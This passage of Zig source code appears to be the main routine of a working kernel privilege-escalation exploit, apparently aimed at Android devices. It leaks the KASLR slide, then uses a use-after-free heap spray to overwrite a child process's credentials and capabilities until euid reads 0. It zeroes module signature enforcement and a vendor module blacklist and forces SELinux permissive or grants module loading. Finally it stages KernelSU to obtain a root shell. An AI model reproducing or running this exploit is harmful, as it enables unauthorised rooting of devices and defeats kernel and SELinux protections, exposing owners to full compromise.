                sys.log("[-] KASLR leak: neither uhid nor trace-leak is configured\n", .{});
            }
        }
    }
    if (!leak_ok) {
        sys.log("[-] KASLR leak failed (use --slide or set the selected leak mode in profile)\n", .{});
        return 1;
    }
    if (!profile.have_slide and !used_trace) {
        sys.log("[+] worker.func = 0x{x}  slide = 0x{x}\n", .{ profile.uhid.worker_link +% slide, slide });
    }
    if (opts.leak_only) return 0;

    if (release.len == 0) {
        sys.log("[-] uname release unavailable\n", .{});
        return 1;
    }
    const syms_arg = opts.syms_path orelse {
        sys.log("[-] --syms PATH is required\n", .{});
        usage();
        return 2;
    };
    const syms_path = resolvePath(syms_arg, &syms_buf);
    const rename_to: ?[]const u8 = if (profile.module_blacklist != 0) "kernelsu_lkm" else null;
    if (rename_to) |name| sys.log("[*] module name -> {s} (vendor blacklist)\n", .{name});
    elf.patchKo(opts.ko_path, config.PATCHED_KO, syms_path, slide, release, rename_to) catch {
        sys.log("[-] module pre-patch failed; refusing to load a stale module\n", .{});
        return 1;
    };
    if (std.mem.eql(u8, std.mem.span(opts.ksud_path), config.STAGED_KSUD)) {
        _ = sys.c.chmod(config.STAGED_KSUD, 0o755);
    } else if (!sys.copyFile(opts.ksud_path, config.STAGED_KSUD, 0o755)) {
        sys.log("[-] cannot stage ksud from {s} errno={d}\n", .{ std.mem.span(opts.ksud_path), sys.errno() });
        return 1;
    }

    if (!trace.tracePrepare()) {
        sys.log("[-] trace prepare failed\n", .{});
        return 1;
    }
    if (!uaf.spraySetup()) return 1;

    const raw = sys.allocator.alloc(u8, config.TRACE_BUF_BYTES) catch {
        sys.log("[-] trace buffer alloc failed\n", .{});
        return 1;
    };

    var R: u64 = 0;
    var child: c_int = -1;
    var go: c_int = -1;
    var st: c_int = -1;
    var attempt: usize = 0;
    while (attempt < 96 and R == 0) : (attempt += 1) {
        var g: c_int = -1;
        var s: c_int = -1;
        const c = spawnWaitChild(opts.cpu, &g, &s) orelse break;
        trace.traceReset();
        _ = sys.writeTextFile(config.TR_PATH ++ "/tracing_on", "1");
        _ = sys.writeAll(g, "A");
        var hello: u32 = 0;
        const hello_ok = sys.readFull(s, std.mem.asBytes(&hello)) and hello == config.CHILD_HELLO;
        if (!hello_ok) sys.log("[-] child {d} exec handshake failed\n", .{c});
        _ = sys.writeTextFile(config.TR_PATH ++ "/tracing_on", "0");
        const n = trace.traceReadCpu(opts.cpu, raw);
        if (n > 0) {
            _ = trace.traceCredPtr(raw[0..@intCast(n)], c, &profile);
            sys.log("[*] trace pairs={d}\n", .{trace.state.npairs});
            if (hello_ok and trace.state.npairs >= profile.min_pairs) {
                R = trace.state.pair_cred[0];
                child = c;
                go = g;
                st = s;
            }
        }
        if (R == 0) {
            _ = sys.writeAll(g, "Q");
            _ = sys.c.kill(c, sys.SIGKILL);
            _ = sys.c.close(g);
            _ = sys.c.close(s);
            var ws: c_int = 0;
            _ = sys.c.waitpid(c, &ws, sys.WNOHANG);
        }
    }
    sys.allocator.free(raw);
    if (R == 0) {
        sys.log("[-] no reachable child cred\n", .{});
        return 1;
    }
    sys.log("[+] child {d} cred = 0x{x} (direct vals path)\n", .{ child, R });

    var cand: [12]u64 = undefined;
    var nc: usize = 0;
    var k: usize = 0;
    while (k < trace.state.npairs and nc < 12) : (k += 1) {
        cand[nc] = trace.state.pair_cred[k];
        nc += 1;
    }
    k = 0;
    while (k < trace.state.tr_npts and nc < 12) : (k += 1) {
        var dup = false;
        var j: usize = 0;
        while (j < nc) : (j += 1) {
            if (cand[j] == trace.state.tr_ptrs[k]) dup = true;
        }
        if (!dup) {
            cand[nc] = trace.state.tr_ptrs[k];
            nc += 1;
        }
    }
    if (nc == 0) {
        cand[0] = R;
        nc = 1;
    }
    sys.log("[*] probing {d} cred candidates (first=0x{x})\n", .{ nc, cand[0] });
    k = 0;
    while (k < nc) : (k += 1) sys.log("[*] cand[{d}]=0x{x}\n", .{ k, cand[k] });

    var live: u64 = 0;
    k = 0;
    while (k < nc and live == 0) : (k += 1) {
        const tries: usize = if (k == 0) 4 else 2;
        var t: usize = 0;
        while (t < tries and live == 0) : (t += 1) {
            if (!uaf.directUafWrite(&profile, cand[k] + profile.cred_euid_off, opts.spray_n, opts.spread_ms)) continue;
            uaf.sprayDrain();
            if (!sys.writeAll(go, "E")) break;
            var eu: u32 = 0xffffffff;
            if (!sys.readFull(st, std.mem.asBytes(&eu))) break;
            sys.log("[*] cand {d}/{d} try {d} euid={d}\n", .{ k + 1, nc, t + 1, eu });
            if (eu == 0) live = cand[k];
        }
    }
    if (live == 0) {
        sys.log("[-] no live cred among {d} candidates\n", .{nc});
        return 1;
    }
    R = live;
    sys.log("[+] live cred 0x{x} via euid oracle\n", .{R});

    var caps: [2]u64 = .{ 0, 0 };
    var caps_ok = false;
    var round: usize = 0;
    while (round < 20 and !caps_ok) : (round += 1) {
        const need_low = (caps[0] & 0x000000000000000e) != 0x000000000000000e;
        var need_mid = (caps[0] & 0x0000000e00050000) != 0x0000000e00050000;
        var need_high = (caps[0] & 0x0005000000000000) != 0x0005000000000000;
        var need_bnd = (caps[1] & 0xffff) != 0x0e;
        if (need_low) {
            _ = uaf.directUafWrite(&profile, R + profile.cred_cap1, opts.spray_n, opts.spread_ms);
            uaf.sprayDrain();
            need_mid = true;
            need_high = true;
            need_bnd = true;
        }
        if (need_mid) {
            _ = uaf.directUafWrite(&profile, R + profile.cred_cap2, opts.spray_n, opts.spread_ms);
            uaf.sprayDrain();
            need_high = true;
            need_bnd = true;
        }
        if (need_high or need_bnd) {
            _ = uaf.directUafWrite(&profile, R + profile.cred_cap3, opts.spray_n, opts.spread_ms);
            uaf.sprayDrain();
        }
        caps[0] = 0;
        caps[1] = 0;
        if (!sys.writeAll(go, "C") or !sys.readFull(st, std.mem.asBytes(&caps))) break;
        sys.log("[*] cap_effective=0x{x} cap_bnd=0x{x}\n", .{ caps[0], caps[1] });
        if (caps[0] == 0x0005000e0005000e and (caps[1] & 0xffff) == 0x0e) caps_ok = true;
    }
    if (!caps_ok) {
        sys.log("[-] caps incomplete (eff=0x{x} bnd=0x{x})\n", .{ caps[0], caps[1] });
        return 1;
    }

    var cfg_buf: [384]u8 = undefined;
    const cfg = std.fmt.bufPrint(&cfg_buf, "inline 0x{x} {s} {s}\n", .{ slide, config.PATCHED_KO, config.STAGED_KSUD }) catch return 1;
    if (!sys.writeAllFile(config.CFG_PATH, cfg, 0o644)) {
        sys.log("[-] cannot write ksu config errno={d}\n", .{sys.errno()});
        return 1;
    }

    var avc_ok = false;
    var module_ok = false;
    var permissive_direct = false;
    const avc_pre = trace.selinuxEnforceNow() == 0;
    const avc_uaf: u64 = if (profile.selinux_avc != 0) profile.selinux_avc +% slide else 0;
    sys.log("[*] avc: parent enforce={d}\n", .{trace.selinuxEnforceNow()});

    if (profile.sig_enforce != 0) {
        uaf.uafClearZero(&profile, profile.sig_enforce +% slide, 6, opts.spray_n, opts.spread_ms, "sig_enforce");
        sys.log("[*] sig_enforce clear fired 6x at 0x{x} (left off for later modules)\n", .{profile.sig_enforce +% slide});
    }
    if (profile.module_blacklist != 0) {
        uaf.uafClearZero(&profile, profile.module_blacklist +% slide, 4, opts.spray_n, opts.spread_ms, "module_blacklist");
        sys.log("[*] module_blacklist clear fired 4x at 0x{x}\n", .{profile.module_blacklist +% slide});
    }
    if (avc_pre) {
        sys.log("[*] avc: already permissive, grant not needed\n", .{});
        avc_ok = true;
    }
    if (!avc_ok) {
        _ = uaf.directUafWriteSyn(&profile, R + profile.cred_fsuid_off, opts.spray_n, opts.spread_ms);
        uaf.sprayDrain();
        if (avc_uaf != 0) {
            if (!trace.avcThresholdSet(&profile, avc_uaf, config.AVC_THRESHOLD_HIGH, opts.spray_n, opts.spread_ms)) {
                sys.log("[*] avc: threshold raise failed entries={d}\n", .{trace.avcEntriesNow()});
            } else {
                sys.log("[*] avc: threshold={d} entries={d}\n", .{ trace.avcThresholdNow(), trace.avcEntriesNow() });
            }
        }
        avc_ok = avcTry(go, st, &profile, R, opts.spray_n, opts.spread_ms, 2);
    }
    if (!avc_ok and profile.selinux_avc != 0) {
        const sstate = profile.selinux_avc + 0x1820 +% slide;
        var t: usize = 0;
        while (t < 4 and !avc_ok) : (t += 1) {
            _ = uaf.directUafWriteSyn(&profile, sstate -% 7, opts.spray_n, opts.spread_ms);
            uaf.sprayDrain();
            sys.sleepMs(50);
            if (trace.selinuxEnforceNow() == 0) {
                sys.log("[+] selinux_state-7 zero: permissive (try {d}, verified)\n", .{t + 1});
                permissive_direct = true;
                avc_ok = true;
            }
        }
        if (!avc_ok) sys.log("[*] selinux_state zero missed after 4 tries\n", .{});
    }
    if (!avc_ok and trace.state.avc_vendor_block) {
        sys.log("[*] avc: vendor rejects the setenforce write; granting module_load instead\n", .{});
        if (moduleGrant(go, st, child, &profile, avc_uaf, opts.spray_n, opts.spread_ms, slide)) {
            module_ok = true;
            sys.log("[+] module_load granted (SELinux stays Enforcing)\n", .{});
        }
    }
    var evict: usize = 0;
    while (evict < 3 and !avc_ok and !trace.state.avc_vendor_block) : (evict += 1) {
        sys.log("[*] avc: cache evict {d}/3\n", .{evict + 1});
        if (!trace.avcEvictAndRestore(&profile, avc_uaf, config.AVC_THRESHOLD_HIGH, opts.spray_n, opts.spread_ms)) {
            sys.log("[-] avc: threshold restore failed\n", .{});
            break;
        }
        sys.log("[*] avc: threshold={d} entries={d}\n", .{ trace.avcThresholdNow(), trace.avcEntriesNow() });
        avc_ok = avcTry(go, st, &profile, R, opts.spray_n, opts.spread_ms, 2);
    }
    if (!avc_ok and !module_ok) {
        sys.log("[-] avc: grant failed\n", .{});
        return 1;
    }
    if (avc_ok) {
        if (permissive_direct) {
            sys.log("[+] avc: permissive via selinux_state zero\n", .{});
        } else sys.log("[+] avc: shell setenforce granted\n", .{});
    }

    if (!module_ok) {
        if (profile.sig_enforce != 0) {
            uaf.uafClearZero(&profile, profile.sig_enforce +% slide, 4, opts.spray_n, opts.spread_ms, "sig_enforce(release)");
        }
        sys.log("[*] releasing child (flag-gated)\n", .{});
        _ = sys.writeAll(go, "X");
        _ = sys.writeAllFile(config.GO_FLAG, "1", 0o644);
    } else {
        sys.log("[*] child is running the KSU stage in :ksu:\n", .{});
    }

    var printed: usize = 0;
    const deadline = sys.nowMs() + 180000;
    while (sys.nowMs() < deadline) {
        streamKsuOut(&printed);
        if (fileHasContent(config.OUT_KSU, "KSU_DONE")) break;
        sys.sleepMs(200);
    }
    streamKsuOut(&printed);
    sys.log("[*] ksu stage finished\n", .{});
    sys.sleepMs(2000);

    printFile(config.OUT_KSU);
    printFile(config.OUT_FINAL);
    printFile(config.OUT_EXEC);
    printFile(config.OUT_SH);
    sys.unlink(config.GO_FLAG);

    var status: c_int = 0;
    var w: usize = 0;
    while (w < 30) : (w += 1) {
        const r = sys.c.waitpid(child, &status, sys.WNOHANG);
        if (r == child) {
            sys.log("[+] child shell exited status=0x{x}\n", .{@as(u32, @bitCast(status))});
            break;
        }
        sys.sleepMs(100);
    }
    uaf.sprayRelease();
    sys.log("[+] done\n", .{});
    return 0;
}
